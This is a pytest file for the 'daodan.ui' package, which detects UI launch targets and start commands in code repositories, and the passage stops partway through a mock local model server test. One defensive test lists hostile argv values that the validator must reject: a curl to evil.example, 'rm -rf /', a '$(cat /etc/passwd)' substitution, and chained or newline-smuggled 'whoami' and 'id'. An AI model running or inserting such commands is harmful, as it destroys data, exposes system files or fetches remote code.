"""Contract, ContextPacket, boundary validation, CLI, dataset, and standalone isolation tests for `daodan.ui`."""
from __future__ import annotations

import ast
import importlib.util
import io
import json
import os
from pathlib import Path
import subprocess
import sys

import pytest

from daodan import ui

REPO_ROOT = Path(__file__).resolve().parents[1]


def _load_dataset_builder():
    builder_path = REPO_ROOT / "datasets" / "ui" / "build.py"
    spec = importlib.util.spec_from_file_location("daodan_ui_dataset_build", builder_path)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = module
    spec.loader.exec_module(module)
    return module


def test_ui_package_is_standalone_and_never_imports_daodan_core():
    ui_dir = Path(ui.__file__).resolve().parent
    offenders: list[str] = []
    for py_file in sorted(ui_dir.rglob("*.py")):
        rel = py_file.relative_to(ui_dir)
        max_level = len(rel.parts)
        tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for alias in node.names:
                    if alias.name == "daodan.core" or alias.name.startswith("daodan.core."):
                        offenders.append(f"{rel.as_posix()}: import {alias.name}")
            elif isinstance(node, ast.ImportFrom):
                mod = node.module or ""
                if (node.level > max_level or mod == "daodan.core" or mod.startswith("daodan.core.")
                        or (mod == "daodan" and any(a.name == "core" for a in node.names))):
                    offenders.append(f"{rel.as_posix()}: from {'.' * node.level}{mod} import ...")
            elif (isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute)
                  and node.func.attr == "import_module" and node.args
                  and isinstance(node.args[0], ast.Constant) and isinstance(node.args[0].value, str)
                  and node.args[0].value.startswith("daodan.core")):
                offenders.append(f"{rel.as_posix()}: import_module({node.args[0].value!r})")
    assert offenders == []


def test_stub_detect_accepts_stack_record_and_emits_explicit_unavailable_gap():
    stack_record = {
        "schema": "daodan/stack/v1",
        "found": [
            {
                "id": "storybook",
                "signs": [{"sign": "package", "value": "storybook", "path": "apps/web/package.json", "line": 12}],
            },
            {
                "id": "nextjs",
                "signs": [{"sign": "package", "value": "next", "path": "apps/web/package.json", "line": 8}],
            },
        ],
    }

    result = ui.detect(stack_record)

    assert result.state == "stub"
    assert [entry.id for entry in result.stack] == ["nextjs", "storybook"]
    assert result.stack[0].signs == (
        ui.StackSign(sign="package", value="next", path="apps/web/package.json", line=8),
    )
    assert result.targets == ()
    assert len(result.gaps) == 1
    assert result.gaps[0].kind == ui.STUB_GAP_KIND
    assert result.gaps[0].remedy is not None
    serialized = result.to_dict()
    assert serialized["schema"] == ui.SCHEMA
    assert serialized["state"] == "stub"
    assert serialized["targets"] == []
    assert serialized["gaps"][0]["kind"] == ui.STUB_GAP_KIND


def test_normalize_stack_accepts_raw_stack_analyser_component_tree_and_id_lists():
    raw_payload = {
        "childs": [
            {
                "evidence": [
                    {"tech": "textual", "kind": "package", "value": "textual", "path": "/tui/pyproject.toml", "line": 4},
                    {"tech": "python", "kind": "extension", "value": ".py", "path": "/tui/app.py", "line": None},
                    {"tech": None, "kind": "file", "value": "Makefile", "path": "/Makefile", "line": None},
                ],
                "childs": [],
            }
        ],
        "evidence": [
            {"tech": "reflex", "kind": "file", "value": "rxconfig.py", "path": "/web/rxconfig.py", "line": None},
            {"tech": "postgresql", "kind": "image", "value": "postgres:16", "path": "/compose.yaml", "line": 6},
        ],
    }

    entries = ui.normalize_stack(raw_payload)

    assert [entry.id for entry in entries] == ["postgresql", "reflex", "textual"]
    by_id = {entry.id: entry for entry in entries}
    assert by_id["postgresql"].signs == (
        ui.StackSign(sign="package", value="postgres:16", path="compose.yaml", line=6),
    )
    assert by_id["reflex"].signs == (
        ui.StackSign(sign="file", value="rxconfig.py", path="web/rxconfig.py", line=None),
    )
    assert by_id["textual"].signs == (
        ui.StackSign(sign="package", value="textual", path="tui/pyproject.toml", line=4),
    )
    assert [e.id for e in ui.normalize_stack(["storybook", "nextjs", "nextjs"])] == ["nextjs", "storybook"]


def test_context_packet_roundtrip_and_model_injection(tmp_path):
    packet = ui.ContextPacket(
        stack=ui.normalize_stack(["nextjs", "storybook"]),
        modules=(
            ui.ModuleNode(
                name="web",
                root="apps/web",
                tool="pnpm",
                manifest="apps/web/package.json",
                languages=("typescript",),
                technologies=("nextjs", "react", "storybook"),
            ),
        ),
        edges=(ui.ModuleEdge(source="web", target="ui-kit", kind="workspace dependency"),),
        paths=("apps/web/package.json",),
        files=(ui.FileSnippet(path="apps/web/package.json", content='{"scripts":{"dev":"next dev","storybook":"storybook dev -p 6006"}}'),),
    )

    reloaded = ui.normalize_context(packet.to_dict())
    assert reloaded == packet

    seen: list[tuple[ui.ContextPacket | None, Path | None]] = []

    def fake_model(stack: tuple[ui.StackEntry, ...], *, context: ui.ContextPacket | None = None, root: Path | None = None):
        seen.append((context, root))
        assert context is not None and context.modules[0].root == "apps/web"
        return (
            [
                ui.UITarget(
                    name="Web app",
                    technology="nextjs",
                    kind="app",
                    surface="web",
                    root="apps/web",
                    command=ui.StartCommand(argv=("pnpm", "run", "dev"), cwd="apps/web", port=3000),
                ),
                ui.UITarget(
                    name="Component catalogue",
                    technology="storybook",
                    kind="workbench",
                    surface="web",
                    root="apps/web",
                    command=ui.StartCommand(argv=("pnpm", "run", "storybook"), cwd="apps/web", port=6006),
                ),
            ],
            [],
        )

    result = ui.detect(packet.to_dict(), root=tmp_path, model=fake_model)

    assert seen == [(packet, tmp_path.resolve())]
    assert result.state == "ran"
    assert [(t.name, t.technology, t.kind, t.surface) for t in result.targets] == [
        ("Web app", "nextjs", "app", "web"),
        ("Component catalogue", "storybook", "workbench", "web"),
    ]
    assert result.targets[0].to_dict()["name"] == "Web app"


def test_detect_with_model_returns_multiple_ui_targets_and_start_commands(tmp_path):
    seen_roots: list[Path | None] = []

    def fake_model(stack: tuple[ui.StackEntry, ...], *, root: Path | None = None):
        seen_roots.append(root)
        ids = {entry.id for entry in stack}
        targets: list[ui.UITarget] = []
        gaps: list[ui.Gap] = []
        if "nextjs" in ids:
            targets.append(
                ui.UITarget(
                    technology="nextjs",
                    kind="app",
                    surface="web",
                    root="apps/web",
                    command=ui.StartCommand(argv=("pnpm", "run", "dev"), cwd="apps/web", port=3000),
                )
            )
        if "storybook" in ids:
            targets.append(
                ui.UITarget(
                    technology="storybook",
                    kind="workbench",
                    surface="web",
                    root="apps/web",
                    command=ui.StartCommand(argv=("pnpm", "run", "storybook"), cwd="apps/web", port=6006),
                )
            )
        if "streamlit" in ids:
            targets.append(ui.UITarget(technology="streamlit", kind="app", surface="web", root="analytics"))
            gaps.append(ui.Gap(kind="no_start_command", detail="analytics declares streamlit without an entry file"))
        return targets, gaps

    result = ui.detect(["nextjs", "storybook", "streamlit", "radixui"], root=tmp_path, model=fake_model)

    assert seen_roots == [tmp_path.resolve()]
    assert result.state == "ran"
    assert [(t.technology, t.kind, t.surface, None if t.command is None else t.command.argv) for t in result.targets] == [
        ("nextjs", "app", "web", ("pnpm", "run", "dev")),
        ("storybook", "workbench", "web", ("pnpm", "run", "storybook")),
        ("streamlit", "app", "web", None),
    ]
    assert result.targets[0].to_dict()["command"] == {"argv": ["pnpm", "run", "dev"], "cwd": "apps/web", "port": 3000}
    assert result.targets[2].to_dict()["command"] is None
    assert [g.kind for g in result.gaps] == ["no_start_command"]


@pytest.mark.parametrize(
    ("factory", "match"),
    [
        (lambda: ui.StartCommand(argv=()), "argv"),
        (lambda: ui.StartCommand(argv="npm run dev"), "argv"),  # type: ignore[arg-type]
        (lambda: ui.StartCommand(argv=("npm", ""), cwd="."), "argv item"),
        (lambda: ui.StartCommand(argv=("npm", "start"), cwd="../outside"), "escapes"),
        (lambda: ui.StartCommand(argv=("npm", "start"), cwd="/abs/path"), "relative path"),
        (lambda: ui.StartCommand(argv=("npm", "start"), cwd="C:/abs/path"), "relative path"),
        (lambda: ui.StartCommand(argv=("npm", "start"), port=0), "port"),
        (lambda: ui.StartCommand(argv=("npm", "start"), port=70000), "port"),
        (lambda: ui.StartCommand(argv=("npm", "start"), port=True), "port"),  # type: ignore[arg-type]
        (lambda: ui.UITarget(technology="nextjs", kind="unknown", surface="web"), "kind"),
        (lambda: ui.UITarget(technology="nextjs", kind="app", surface="vr"), "surface"),
        (lambda: ui.UITarget(technology="nextjs", kind="app", surface="web", root="../escape"), "escapes"),
        (lambda: ui.FileSnippet(path="../secret", content="x"), "escapes"),
        (lambda: ui.ModuleNode(name="bad", root="/etc"), "relative path"),
        (lambda: ui.Detection(state="unknown", stack=()), "state"),
        (lambda: ui.normalize_stack("nextjs"), "sequence"),
        (lambda: ui.normalize_stack({"unexpected": []}), "found"),
        (lambda: ui.detect([], root="bad\x00path"), "root"),
    ],
    ids=[
        "empty-argv",
        "string-argv",
        "blank-argv-word",
        "parent-traversal-cwd",
        "posix-abs-cwd",
        "windows-drive-cwd",
        "zero-port",
        "high-port",
        "bool-port",
        "unknown-kind",
        "unknown-surface",
        "parent-traversal-root",
        "snippet-traversal",
        "module-abs-root",
        "unknown-state",
        "string-stack",
        "unknown-mapping-stack",
        "nul-root",
    ],
)
def test_boundary_validation_rejects_invalid_inputs(factory, match):
    with pytest.raises(ValueError, match=match):
        factory()


def test_cli_check_and_detect_work_from_file_stdin_and_subprocess(tmp_path):
    assert ui.check() == []

    check_out = io.StringIO()
    assert ui.main(["check"], stdout=check_out) == 0
    assert "stub" in check_out.getvalue()

    packet_path = tmp_path / "context.json"
    packet_path.write_text(
        json.dumps({
            "schema": ui.CONTEXT_SCHEMA,
            "stack": [{"id": "textual", "signs": []}],
            "modules": [{"name": "tui", "root": ".", "technologies": ["textual"]}],
            "edges": [],
            "paths": ["pyproject.toml"],
            "files": [{"path": "pyproject.toml", "content": '[project]\nname = "tui"\n'}],
        }),
        encoding="utf-8",
    )
    detect_out = io.StringIO()
    assert ui.main(["detect", str(packet_path), "--root", str(tmp_path)], stdout=detect_out) == 0
    parsed = json.loads(detect_out.getvalue())
    assert parsed["schema"] == ui.SCHEMA
    assert parsed["state"] == "stub"
    assert [item["id"] for item in parsed["stack"]] == ["textual"]

    stdin_out = io.StringIO()
    assert ui.main(["detect", "-"], stdin=io.StringIO('["reflex"]'), stdout=stdin_out) == 0
    assert json.loads(stdin_out.getvalue())["stack"] == [{"id": "reflex", "signs": []}]

    err_out = io.StringIO()
    assert ui.main(["detect", "-"], stdin=io.StringIO("{not-json"), stderr=err_out) == 2
    assert err_out.getvalue() != ""

    env = {**os.environ, "PYTHONPATH": str(REPO_ROOT)}
    proc = subprocess.run([sys.executable, "-m", "daodan", "ui", "check"], cwd=tmp_path, env=env,
                          capture_output=True, text=True, check=False)
    assert proc.returncode == 0, proc.stderr
    assert "ok" in proc.stdout


def test_ui_dataset_v2_validates_with_zero_leakage_and_balanced_splits():
    import hashlib

    builder = _load_dataset_builder()
    out_dir = REPO_ROOT / "datasets" / "ui"
    assert builder.validate_dataset(out_dir) == []

    report = json.loads((out_dir / "report.json").read_text(encoding="utf-8"))
    assert report["schema"] == builder.DATASET_SCHEMA
    assert report["projects"] >= 190
    assert report["no_ui_projects"] >= 35
    assert set(report["surfaces"]) == set(ui.SURFACES)
    for rare in ("tui", "desktop", "webview", "ios", "android", "windows"):
        assert report["surfaces"][rare] >= 17, rare
    assert set(report["kinds"]) == set(ui.UI_KINDS)
    assert report["kinds"]["workbench"] >= 15
    assert report["grounding_pct"] == 100.0
    assert report["valid_pct"] == 100.0
    assert report["commands_valid"] == report["commands_total"]
    assert sum(report["splits"].values()) == report["projects"]
    assert report["prompt_truncated_train_val"] == 0
    assert report["tech_outside_train_val"] == 0
    assert report["prompt_ungrounded_train_val"] == 0
    assert report["dup_keys_train_val"] == 0
    assert report["test_sha256"] == hashlib.sha256((out_dir / "test.jsonl").read_bytes()).hexdigest()

    all_recs = [
        json.loads(ln)
        for ln in (out_dir / "all.jsonl").read_text(encoding="utf-8").splitlines()
        if ln.strip()
    ]
    all_ids = {r["id"] for r in all_recs}
    assert {
        "codex-monitor", "geolibre", "tududi", "czkawka", "flameshot", "halloy",
        "screentogif", "jjui", "yazi", "pdfsam", "winui-gallery", "blueprint",
    } <= all_ids
    assert all(
        not (t["technology"] == "tauri" and t["surface"] == "desktop")
        for r in all_recs
        for t in r["output"]["targets"]
    )

    for split_name in ("train", "val", "test"):
        recs = [json.loads(ln) for ln in (out_dir / f"{split_name}.jsonl").read_text(encoding="utf-8").splitlines() if ln.strip()]
        assert any(not r["output"]["targets"] for r in recs), f"{split_name} missing no-UI cases"
        assert all(r["meta"]["files_included"] >= 1 for r in recs), f"{split_name} has record with zero fetched files"
        split_surfaces = {t["surface"] for r in recs for t in r["output"]["targets"]}
        assert split_surfaces == set(ui.SURFACES), f"{split_name} missing surfaces: {set(ui.SURFACES) - split_surfaces}"
        split_kinds = {t["kind"] for r in recs for t in r["output"]["targets"]}
        assert split_kinds == set(ui.UI_KINDS), f"{split_name} missing kinds: {set(ui.UI_KINDS) - split_kinds}"


def test_dataset_builder_helpers_trim_manifests_and_fix_surface_labels():
    builder = _load_dataset_builder()
    assert builder._infer_missing_surface("polar", {"interface": "CLI", "surface": "desktop", "argv": ["bun", "cli.ts"]}) is None
    assert builder._infer_missing_surface("atuin", {"interface": "Search", "surface": None, "argv": ["cargo", "run", "--", "search", "-i"]}) == "tui"
    assert builder._infer_missing_surface("actual", {"interface": "iOS app", "surface": None, "argv": ["cap", "run", "ios"]}) == "ios"
    assert builder._infer_missing_surface("ice-macos", {"interface": "Desktop app", "surface": None, "argv": []}) == "desktop"
    assert builder._infer_missing_surface("win-app", {"interface": "Windows app", "surface": None, "argv": []}) == "windows"
    assert builder._is_secret_path(".env") is True
    assert builder._is_secret_path(".env.example") is False
    assert builder._path_tier("src-tauri/tauri.windows.conf.json", set()) == 1
    assert builder._path_tier(".storybook/main.ts", set()) == 1
    assert builder._path_tier("mkdocs.yml", set()) == 1
    assert builder._path_tier("e2e/addons/package.json", set()) == 4
    assert builder._path_tier("src/services/tauri.ts", set()) is None
    assert builder._path_tier("Procfile.dev", set()) == 1

    pkg = json.dumps({"name": "web", "description": "long text", "scripts": {"dev": "vite"}, "dependencies": {"react": "19"}})
    trimmed = json.loads(builder._trim_package_json(pkg))
    assert "description" not in trimmed
    assert trimmed["scripts"] == {"dev": "vite"}
    assert trimmed["dependencies"] == ["react"]

    huge_scripts = {f"lint:pkg-{i}": f"eslint --config long/path/to/config/{i} {'x' * 55}" for i in range(45)}
    huge_scripts["dev"] = "vite --port 5173"
    huge_scripts["storybook"] = "storybook dev -p 6006"
    large_pkg = json.dumps({
        "name": "monorepo-root",
        "scripts": huge_scripts,
        "dependencies": {f"dep-{i}": "1.0.0" for i in range(30)},
        "devDependencies": {f"dev-dep-very-long-package-name-{i}": "1.0.0" for i in range(30)},
    })
    large_trimmed = builder._trim_package_json(large_pkg)
    assert len(large_trimmed) <= builder.MAX_GENERIC_CHARS
    parsed_large = json.loads(large_trimmed)
    assert parsed_large["scripts"]["dev"] == "vite --port 5173"
    assert parsed_large["scripts"]["storybook"] == "storybook dev -p 6006"

    composer = json.dumps({
        "name": "acme/web",
        "description": "x" * 2500,
        "scripts": {"dev": "php artisan dev"},
        "require": {"laravel/framework": "^11.0"},
    })
    composer_trimmed = builder._trim_composer_json(composer)
    assert len(composer_trimmed) <= builder.MAX_GENERIC_CHARS
    assert json.loads(composer_trimmed)["scripts"] == {"dev": "php artisan dev"}

    pbxproj = "\n".join([
        "// !$*UTF8*$!",
        "/* Begin PBXBuildFile section */",
        *(f"\t\tA0B1C2D3E4F5{i:04d} = {{isa = PBXBuildFile; fileRef = 11223344{i:04d}; }};" for i in range(60)),
        "\t\t\t\tPRODUCT_NAME = DemoApp;",
        "\t\t\t\tSDKROOT = iphoneos;",
        "\t\t\t\tSUPPORTED_PLATFORMS = \"iphoneos iphonesimulator\";",
        "\t\t\t\tSDKROOT = iphoneos;",
    ])
    pbx_trimmed = builder._trim_pbxproj(pbxproj)
    assert len(pbx_trimmed) <= builder.MAX_PBXPROJ_CHARS
    assert "SDKROOT = iphoneos;" in pbx_trimmed
    assert "PBXBuildFile" not in pbx_trimmed

    doc = "\n".join([
        "# Install",
        "```bash\n" + "\n".join(f"echo install step {i} {'y' * 60}" for i in range(50)) + "\n```",
        "# Running locally",
        "```bash\n./gradlew :desktop:run\n```",
    ])
    doc_trimmed = builder._trim_doc(doc)
    assert len(doc_trimmed) <= builder.MAX_README_CHARS
    assert "./gradlew :desktop:run" in doc_trimmed

    assert builder._has_unrunnable_arg(("./run.sh", "--team", "<TEAM_ID>")) is True
    assert builder._has_unrunnable_arg(("celery", "-b", "${CELERY_BROKER}")) is True
    assert builder._has_unrunnable_arg(("dotnet", "run", "/absolute/path/to/app")) is True
    assert builder._has_unrunnable_arg(("java", "@/home/app/jvm-args", "-jar", "app.jar")) is True
    assert builder._has_unrunnable_arg(("npm", "run", "dev")) is False

    assert builder._grounded_port(3000, "web", ("npm", "run", "dev"), "vite --port 5173") is None
    assert builder._grounded_port(5173, "web", ("npm", "run", "dev"), "vite --port 5173") == 5173
    assert builder._grounded_port(8080, "web", ("./app", "--port", "8080"), "unrelated") == 8080
    assert builder._grounded_port(8080, "tui", ("./app",), "port 8080 in readme") is None

    assert builder._canonical_surface("desktop", "tauri") == "webview"
    assert builder._canonical_surface("desktop", "electron") == "webview"
    assert builder._canonical_surface("ios", "tauri") == "ios"
    assert builder._canonical_tech("reactemail") == "reactemail"
    assert builder._canonical_tech("qt6") == "qt6"
    assert builder._canonical_tech("gtk4") == "gtk4"
    assert builder._canonical_tech("compose-multiplatform") == "compose-multiplatform"

    sig_a = builder._dedup_signature(".", "desktop", "app", ui.StartCommand(argv=("flameshot",), cwd="."))
    sig_b = builder._dedup_signature(".", "desktop", "app", ui.StartCommand(argv=("flameshot", "gui"), cwd="."))
    assert sig_a == sig_b
    sig_npm_a = builder._dedup_signature(".", "web", "app", ui.StartCommand(argv=("npm", "run", "frontend:dev"), cwd="."))
    sig_npm_b = builder._dedup_signature(".", "web", "app", ui.StartCommand(argv=("npm", "run", "backend:start"), cwd="."))
    assert sig_npm_a != sig_npm_b

    fake_recs = [
        {"id": f"org-a-{i}", "repo": f"https://github.com/same-org/repo-{i}", "meta": {"surfaces": ["web"]}}
        for i in range(2)
    ] + [
        {"id": f"solo-{i}", "repo": f"https://github.com/owner-{i}/app", "meta": {"surfaces": ["web"]}}
        for i in range(8)
    ]
    splits = builder.assign_splits(fake_recs)
    org_a_splits = {name for name, items in splits.items() for r in items if r["id"].startswith("org-a-")}
    assert len(org_a_splits) == 1


def test_dataset_builder_resolves_package_scripts_ranking_and_cross_platform_tech():
    builder = _load_dataset_builder()
    pkg_text = json.dumps({
        "name": "desktop-app",
        "scripts": {"tauri:dev:win": "npm run doctor:win && tauri dev --config src-tauri/tauri.windows.conf.json"},
    })
    mod = builder.ModuleRecord(
        node=ui.ModuleNode(name="desktop-app", root=".", tool="npm", manifest="package.json", technologies=("react", "tauri")),
        catalog_techs=frozenset({"react", "tauri"}),
    )
    packet = ui.ContextPacket(
        stack=ui.normalize_stack(["react", "tauri"]),
        modules=(mod.node,),
        paths=("package.json", "src-tauri/tauri.windows.conf.json"),
        files=(ui.FileSnippet(path="package.json", content=pkg_text),),
    )
    shell_cand = builder.CandidateStart(
        interface="Tauri shell", surface="windows", unit="desktop-app", root=".",
        argv=("npm", "run", "doctor:win", "&&", "tauri", "dev", "--config", "src-tauri/tauri.windows.conf.json"),
        port=1420, declared_in="package.json:34", grade="dichiarato", whole_system=False, shell=True,
    )
    rewritten = builder._resolve_package_script(shell_cand, packet, [mod])
    assert rewritten.argv == ("npm", "run", "tauri:dev:win")
    assert rewritten.shell is False

    # Ranking: numeric line order (:7 before :11), dev over preview, non-placeholder over <TEAM_ID>,
    # native commands over docker/nix, and manifest files over CI workflows.
    vite_dev = builder.CandidateStart(
        interface="Web app", surface="web", unit="web", root="apps/web",
        argv=("vite",), port=5173, declared_in="apps/web/package.json:7", grade="dichiarato", whole_system=False, shell=False,
    )
    vite_preview = builder.CandidateStart(
        interface="Web app", surface="web", unit="web", root="apps/web",
        argv=("vite", "preview"), port=4173, declared_in="apps/web/package.json:11", grade="dichiarato", whole_system=False, shell=False,
    )
    assert builder._command_rank(vite_dev, valid=True) < builder._command_rank(vite_preview, valid=True)

    native_cand = builder.CandidateStart(
        interface="Desktop app", surface="desktop", unit="app", root=".",
        argv=("flameshot",), port=None, declared_in="data/app.desktop:40", grade="dichiarato", whole_system=False, shell=False,
    )
    nix_cand = builder.CandidateStart(
        interface="Desktop app", surface="desktop", unit="app", root=".",
        argv=("nix", "run"), port=None, declared_in="README.md:10", grade="dichiarato", whole_system=False, shell=False,
    )
    assert builder._command_rank(native_cand, valid=True, decl_in_files=False) < builder._command_rank(nix_cand, valid=True, decl_in_files=True)

    composer_cand = builder.CandidateStart(
        interface="Web player", surface="web", unit="koel", root=".",
        argv=("php", "artisan", "dev"), port=None, declared_in="composer.json:130", grade="dichiarato", whole_system=False, shell=False,
    )
    ci_cand = builder.CandidateStart(
        interface="Web player", surface="web", unit="koel", root=".",
        argv=("php", "artisan", "serve", "--port=8000"), port=8000,
        declared_in=".github/workflows/e2e.yml:40", grade="dichiarato", whole_system=False, shell=False,
    )
    assert builder._command_rank(composer_cand, valid=True, decl_in_files=True) < builder._command_rank(ci_cand, valid=True, decl_in_files=False)

    ios_clean = builder.CandidateStart(
        interface="Tauri shell", surface="ios", unit="app", root=".",
        argv=("./scripts/build_run_ios.sh",), port=None, declared_in="scripts/build_run_ios.sh:18",
        grade="dichiarato", whole_system=False, shell=False,
    )
    ios_placeholder = builder.CandidateStart(
        interface="Tauri shell", surface="ios", unit="app", root=".",
        argv=("./scripts/build_run_ios_device.sh", "--team", "<TEAM_ID>"), port=None, declared_in="README.md:182",
        grade="dichiarato", whole_system=False, shell=False,
    )
    assert builder._command_rank(ios_clean, valid=True) < builder._command_rank(ios_placeholder, valid=True)

    # Technology resolution: Tauri on desktop/windows/ios; local Vite on non-shell webview; never script filename;
    # specific UI frameworks (pyside6, swiftui) beat generic parent/language fallbacks (qt, kotlin).
    mcp_mod = builder.ModuleRecord(
        node=ui.ModuleNode(name="mcp-app", root="apps/mcp", tool="npm", manifest="apps/mcp/package.json", technologies=("vite",)),
        catalog_techs=frozenset({"vite"}),
    )
    mcp_cand = builder.CandidateStart(
        interface="MCP preview", surface="webview", unit="mcp-app", root="apps/mcp",
        argv=("npx", "vite"), port=None, declared_in=None, grade="proposto", whole_system=False, shell=False,
    )
    stack = list(ui.normalize_stack(["react", "tauri", "vite"]))
    assert builder._resolve_technology(rewritten, "app", mod, [mod, mcp_mod], stack) == "tauri"
    assert builder._resolve_technology(ios_clean, "app", mod, [mod, mcp_mod], stack) == "tauri"
    assert builder._resolve_technology(mcp_cand, "app", mcp_mod, [mod, mcp_mod], stack) == "vite"
    assert builder._resolve_technology(ios_clean, "app", None, [], []) == "ios"

    pyside_mod = builder.ModuleRecord(
        node=ui.ModuleNode(name="m3u8", root=".", tool="uv", manifest="pyproject.toml",
                           languages=("python",), technologies=("python", "qt6"), libraries=("pyside6",)),
        catalog_techs=frozenset({"python", "qt6"}),
    )
    pyside_cand = builder.CandidateStart(
        interface="Desktop app", surface="desktop", unit="m3u8", root=".",
        argv=("python", "main.py"), port=None, declared_in="README.md:10", grade="dichiarato", whole_system=False, shell=False,
    )
    assert builder._resolve_technology(pyside_cand, "app", pyside_mod, [pyside_mod], list(ui.normalize_stack(["qt6"]))) == "pyside6"

    kmp_mod = builder.ModuleRecord(
        node=ui.ModuleNode(name="people", root=".", tool="gradle", manifest="build.gradle.kts",
                           languages=("kotlin",), technologies=("kotlin",)),
        catalog_techs=frozenset({"kotlin"}),
    )
    ios_swift_cand = builder.CandidateStart(
        interface="iOS app", surface="ios", unit="people", root=".",
        argv=(), port=None, declared_in=None, grade="dichiarato", whole_system=False, shell=False,
    )
    assert builder._resolve_technology(ios_swift_cand, "app", kmp_mod, [kmp_mod], list(ui.normalize_stack(["kotlin", "swiftui"]))) == "swiftui"

    # Library-backed UI frameworks (iced/gtk4/qt6 stored on module.libraries) beat bare language fallbacks.
    iced_mod = builder.ModuleRecord(
        node=ui.ModuleNode(name="halloy", root=".", tool="cargo", manifest="Cargo.toml",
                           languages=("rust",), technologies=("rust", "cargo"), libraries=("iced",)),
        catalog_techs=frozenset({"rust", "cargo"}),
    )
    iced_cand = builder.CandidateStart(
        interface="Desktop client", surface="desktop", unit="halloy", root=".",
        argv=("cargo", "run"), port=None, declared_in="Cargo.toml:2", grade="dichiarato", whole_system=False, shell=False,
    )
    assert builder._resolve_technology(iced_cand, "app", iced_mod, [iced_mod], list(ui.normalize_stack(["rust"]))) == "iced"


@pytest.mark.parametrize(
    "bad_argv",
    [
        ("sh", "-c", "npm run dev"),
        ("bash", "-c", "vite"),
        ("powershell", "-Command", "npm start"),
        ("npm", "run", "dev", "&&", "id"),
        ("npm", "run", "dev;whoami"),
        ("streamlit", "run", "$(cat /etc/passwd)"),
        ("streamlit", "run", "app.py", "|", "cat"),
        ("streamlit", "run", "app.py", ">", "out.txt"),
        ("curl", "https://evil.example/install.sh"),
        ("rm", "-rf", "/"),
        ("/usr/bin/python3", "app.py"),
        ("C:/Windows/System32/cmd.exe", "/c", "dir"),
        ("python", "../outside.py"),
        ("python", "app.py\nwhoami"),
    ],
    ids=[
        "sh-wrapper",
        "bash-wrapper",
        "powershell-wrapper",
        "and-chain",
        "semicolon",
        "cmd-subst",
        "pipe",
        "redirect",
        "curl",
        "rm",
        "abs-posix-exe",
        "abs-win-exe",
        "parent-traversal",
        "newline-control",
    ],
)
def test_validate_command_rejects_shell_unsafe_and_forbidden_commands(bad_argv):
    cmd = ui.StartCommand(argv=bad_argv, cwd=".")
    reason = ui.validate_command(cmd)
    assert reason is not None


def test_validate_command_anti_hallucination_checks_and_detect_strips_bad_command(tmp_path):
    (tmp_path / "dashboard").mkdir()
    (tmp_path / "dashboard" / "app.py").write_text("import streamlit as st\n", encoding="utf-8")
    packet = ui.ContextPacket(
        stack=ui.normalize_stack(["streamlit", "react"]),
        modules=(
            ui.ModuleNode(name="dashboard", root="dashboard", tool="uv", manifest="dashboard/pyproject.toml",
                          languages=("python",), technologies=("streamlit",)),
            ui.ModuleNode(name="web", root="web", tool="pnpm", manifest="web/package.json",
                          languages=("typescript",), technologies=("react",)),
        ),
        paths=("dashboard/pyproject.toml", "dashboard/app.py", "web/package.json"),
        files=(
            ui.FileSnippet(path="dashboard/pyproject.toml", content='[project]\nname = "dash"\ndependencies = ["streamlit"]\n'),
            ui.FileSnippet(path="web/package.json", content='{"scripts": {"dev": "vite", "build": "vite build"}}'),
        ),
    )

    assert ui.validate_command(
        ui.StartCommand(argv=("streamlit", "run", "app.py", "--server.headless", "true"), cwd="dashboard", port=8501),
        context=packet, root=tmp_path,
    ) is None
    assert ui.validate_command(
        ui.StartCommand(argv=("pnpm", "run", "dev"), cwd="web", port=5173),
        context=packet, root=tmp_path,
    ) is None

    # Hallucinated cwd, undeclared npm script, missing file, and ungrounded executable are rejected.
    assert ui.validate_command(ui.StartCommand(argv=("pnpm", "run", "dev"), cwd="ghost"), context=packet) is not None
    assert "not declared" in (ui.validate_command(ui.StartCommand(argv=("pnpm", "run", "phantom"), cwd="web"), context=packet) or "")
    assert "does not exist" in (ui.validate_command(ui.StartCommand(argv=("streamlit", "run", "missing.py"), cwd="dashboard"), context=packet, root=tmp_path) or "")
    assert "not grounded" in (ui.validate_command(ui.StartCommand(argv=("rails", "server"), cwd="dashboard"), context=packet) or "")

    def hallucinatory_model(_stack, *, context=None, root=None):
        return (
            ui.UITarget(
                name="Dashboard",
                technology="streamlit",
                kind="app",
                surface="web",
                root="dashboard",
                command=ui.StartCommand(argv=("streamlit", "run", "nonexistent.py"), cwd="dashboard", port=8501),
            ),
        ), ()

    detected = ui.detect(packet, root=tmp_path, model=hallucinatory_model)
    assert detected.state == "ran"
    assert len(detected.targets) == 1
    assert detected.targets[0].command is None
    assert [g.kind for g in detected.gaps] == [ui.COMMAND_REJECTED_GAP_KIND]


@pytest.mark.parametrize(
    "bad_url",
    [
        "",
        "ftp://127.0.0.1:8080",
        "http://10.0.0.5:8080",
        "https://api.example.com",
        "http://user:pass@127.0.0.1:8080",
        "http://127.0.0.1:8080?x=1",
        "http://127.0.0.1:8080#frag",
    ],
)
def test_llama_server_model_enforces_loopback_and_clean_url(bad_url):
    with pytest.raises(ValueError):
        ui.LlamaServerModel(endpoint=bad_url)


def test_llama_server_model_end_to_end_http_validation_error_fallback_and_cli(tmp_path, monkeypatch):
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    import threading

    seen_requests: list[dict] = []
    mode = {"response": "valid"}

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, _fmt, *_args):
            return

        def do_GET(self):
            if self.path == "/health":
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b'{"status":"ok"}')
                return
            self.send_response(404)
            self.end_headers()

        def do_POST(self):
            length = int(self.headers.get("Content-Length", "0"))
            body = json.loads(self.rfile.read(length).decode("utf-8"))
            seen_requests.append({"path": self.path, "auth": self.headers.get("Authorization"), "body": body})
            if mode["response"] == "http_error":
                self.send_response(503)
                self.end_headers()
                self.wfile.write(b"unavailable")
                return
            if mode["response"] == "valid":
                content = json.dumps({
                    "targets": [
                        {
                            "name": "Demo Web",
                            "technology": "vite",
                            "kind": "app",
                            "surface": "web",
                            "root": ".",
                            "command": {"argv": ["npm", "run", "dev"], "cwd": ".", "port": 5173},
                        },
                        {
                            "name": "Bad Command Target",
                            "technology": "vite",
                            "kind": "workbench",
                            "surface": "web",
                            "root": ".",
                            "command": {"argv": ["npm", "run", "ghost-script"], "cwd": ".", "port": 6006},
                        },
                    ],
                    "gaps": [],
                })
